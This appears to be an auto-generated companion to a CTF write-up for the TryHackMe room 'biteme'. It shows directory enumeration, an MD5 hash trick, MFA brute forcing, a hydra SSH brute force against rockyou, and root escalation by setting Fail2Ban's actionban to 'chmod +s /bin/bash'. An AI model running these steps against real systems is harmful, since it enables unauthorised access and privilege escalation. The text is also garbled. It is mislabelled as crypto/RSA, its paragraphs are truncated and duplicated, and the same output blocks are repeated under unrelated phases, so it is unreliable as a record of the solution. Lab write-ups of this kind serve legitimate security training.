# biteme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D3427181BF0C70D`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/biteme/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/biteme/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe biteme room, you'll learn: PHP file syntax highlighting, reviewing PHP source code to find logical vulnerability, writing custom python script to bruteforce MFA (Multi-Factor Authentication), Fail2Ban and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe biteme room, you'll learn: PHP file syntax highlighting, reviewing PHP source code to find logical vulnerability, writing custom python script to bruteforce MFA (Multi-Factor Authentication), Fail2Ban and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for biteme and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

gobuster, dirb, python, file, john, hydra

## Phases

### analysis: Background

Stay out of my server! Difficulty: Medium Overall difficulty for me: Medium Initial foothold: Medium Privilege escalation: Easy

**Expected:** Start the machine and get the flags...

### analysis: HTTP on Port 80

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100
[...]
/console              (Status: 301) [Size: 312] [--> http://{target_ip}/console/]
...
NAME:

    Securimage - A PHP class for creating captcha images and audio with many options.

VERSION:

    3.6.8
[...]
...
AddType application/x-httpd-php-source .phps
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p            
jason_test_account
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 gen_md5hash.py
[+] Found the last 3 MD5 characters are equals to 001!
[+] Before MD5 hash: muhuo
[+] After MD5 hash: 01402432df5dac990ba03e0d00382001
...
A 4 digit code has been sent to your device
...
fred we need to put some brute force protection on here remind me in the morning jason
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 mfa_brute.py
[+] Bruteforcing code: 2416
[+] Found MFA code: 2416

### analysis: HTTP on Port 80 (command 2)

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# searchsploit securimage
---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
PHP Captcha / Securimage 2.0.2 - Authentication Bypass                            | php/webapps/17309.txt
Securimage - 'example_form.php' Cross-Site Scripting                              | php/webapps/38509.txt
WordPress Plugin Securimage-WP - 'siwp_test.php' Cross-Site Scripting             | php/webapps/38510.txt
---------------------------------------------------------------------------------- ---------------------------------

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100
[...]
/console              (Status: 301) [Size: 312] [--> http://{target_ip}/console/]
...
NAME:

    Securimage - A PHP class for creating captcha images and audio with many options.

VERSION:

    3.6.8
[...]
...
AddType application/x-httpd-php-source .phps
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p            
jason_test_account
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 gen_md5hash.py
[+] Found the last 3 MD5 characters are equals to 001!
[+] Before MD5 hash: muhuo
[+] After MD5 hash: 01402432df5dac990ba03e0d00382001
...
A 4 digit code has been sent to your device
...
fred we need to put some brute force protection on here remind me in the morning jason
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 mfa_brute.py
[+] Bruteforcing code: 2416
[+] Found MFA code: 2416

### analysis: HTTP on Port 80 (command 3)

Let's enumerate hidden directory via gobuster first! Gobuster: In the above gobuster output, we can see that there is a /console/ directory: /console/: It's a login page. Let's try SQL injection to bypass authentication: Nope. It might not vulnerable to SQL injection. I also see that the login page is using securimage for captcha. /console/securimage/README.txt: We can try to searching public exploits for this securimage version. But no dice... However, in the View-Source of the /console/index.p

Documented artifact:

      function handleSubmit() {
        eval(function(p,a,c,k,e,r){e=function(c){return c.toString(a)};if(!''.replace(/^/,String)){while(c--)r[e(c)]=k[c]||e(c);k=[function(e){return r[e]}];e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);return p}('0.1(\'2\').3=\'4\';5.6(\'@7 8 9 a b c d e f g h i... j\');',20,20,'document|getElementById|clicked|value|yes|console|log|fred|I|turned|on|php|file|syntax|highlighting|for|you|to|review|jason'.split('|'),0,{}))
        return true;
      }

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100
[...]
/console              (Status: 301) [Size: 312] [--> http://{target_ip}/console/]
...
NAME:

    Securimage - A PHP class for creating captcha images and audio with many options.

VERSION:

    3.6.8
[...]
...
AddType application/x-httpd-php-source .phps
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# echo "6a61736f6e5f746573745f6163636f756e74" | xxd -r -p            
jason_test_account
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 gen_md5hash.py
[+] Found the last 3 MD5 characters are equals to 001!
[+] Before MD5 hash: muhuo
[+] After MD5 hash: 01402432df5dac990ba03e0d00382001
...
A 4 digit code has been sent to your device
...
fred we need to put some brute force protection on here remind me in the morning jason
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# python3 mfa_brute.py
[+] Bruteforcing code: 2416
[+] Found MFA code: 2416

### analysis: jason to fred

Sudo permission: In the sudo permission, we can execute any command as root, but it requires password. However, we can execute any command as user fred without password! (NOPASSWD) To do so, I'll: Spawn a bash shell as user fred: I'm fred!

Documented artifact:
jason@biteme:~$ sudo -l
Matching Defaults entries for jason on biteme:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jason may run the following commands on biteme:
    (ALL : ALL) ALL
    (fred) NOPASSWD: ALL

**Expected:** jason@biteme:~$ sudo -u fred /bin/bash
fred@biteme:~$ whoami;id
fred
uid=1001(fred) gid=1001(fred) groups=1001(fred)

### analysis: fred to root

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config

Documented artifact:
fred@biteme:~$ sudo -l
Matching Defaults entries for fred on biteme:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User fred may run the following commands on biteme:
    (root) NOPASSWD: /bin/systemctl restart fail2ban

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf
[...]
# Option:  actionban
# Notes.:  command executed when banning an IP. Take care that the
#          command is executed with Fail2Ban user rights.
# Tags:    See jail.conf(5) man page
# Values:  CMD
#
actionban =  -I f2b- 1 -s  -j 
[...]
...
fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
...
fred@biteme:/etc/fail2ban/action.d$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
fred@biteme:/etc/fail2ban/action.d$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
biteme
uid=1001(fred) gid=1001(fred) euid=0(root) egid=0(root) groups=0(root),1001(fred)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:62:cd:c5:ec:75 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3001sec preferred_lft 3001sec
    inet6 fe80::62:cdff:fec5:ec75/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: fred to root (command 2)

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config

Documented artifact:
fred@biteme:~$ find /etc -writable -ls 2>/dev/null
   156253      4 drwxrwxrwx   2 root     root         4096 Nov 13  2021 /etc/fail2ban/action.d
   142010      4 -rw-r--r--   1 fred     root         1420 Nov 13  2021 /etc/fail2ban/action.d/iptables-multiport.conf

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf
[...]
# Option:  actionban
# Notes.:  command executed when banning an IP. Take care that the
#          command is executed with Fail2Ban user rights.
# Tags:    See jail.conf(5) man page
# Values:  CMD
#
actionban =  -I f2b- 1 -s  -j 
[...]
...
fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
...
fred@biteme:/etc/fail2ban/action.d$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
fred@biteme:/etc/fail2ban/action.d$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
biteme
uid=1001(fred) gid=1001(fred) euid=0(root) egid=0(root) groups=0(root),1001(fred)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:62:cd:c5:ec:75 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3001sec preferred_lft 3001sec
    inet6 fe80::62:cdff:fec5:ec75/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: fred to root (command 3)

Sudo permission: User fred is able to run /bin/systemctl restart fail2ban as root without password, and we can gain root privilege from it Fail2ban is an intrusion prevention software framework. Written in the Python programming language, it is designed to prevent against brute-force attacks. It is able to run on POSIX systems that have an interface to a packet-control system or firewall installed locally, such as iptables or TCP Wrapper. (Source: Wikipedia) To do so, I'll: Find writable config

Documented artifact:
actionban = chmod +s /bin/bash

**Expected:** fred@biteme:/etc/fail2ban/action.d$ cat iptables-multiport.conf
[...]
# Option:  actionban
# Notes.:  command executed when banning an IP. Take care that the
#          command is executed with Fail2Ban user rights.
# Tags:    See jail.conf(5) man page
# Values:  CMD
#
actionban =  -I f2b- 1 -s  -j 
[...]
...
fred@biteme:/etc/fail2ban/action.d$ sudo /bin/systemctl restart fail2ban
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/biteme]
└─# hydra -l anyuser -P /usr/share/wordlists/rockyou.txt ssh://$RHOSTS
[...]
...
fred@biteme:/etc/fail2ban/action.d$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
fred@biteme:/etc/fail2ban/action.d$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
biteme
uid=1001(fred) gid=1001(fred) euid=0(root) egid=0(root) groups=0(root),1001(fred)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:62:cd:c5:ec:75 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3001sec preferred_lft 3001sec
    inet6 fe80::62:cdff:fec5:ec75/64 scope link 
       valid_lft forever preferred_lft forever

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/biteme/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/biteme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
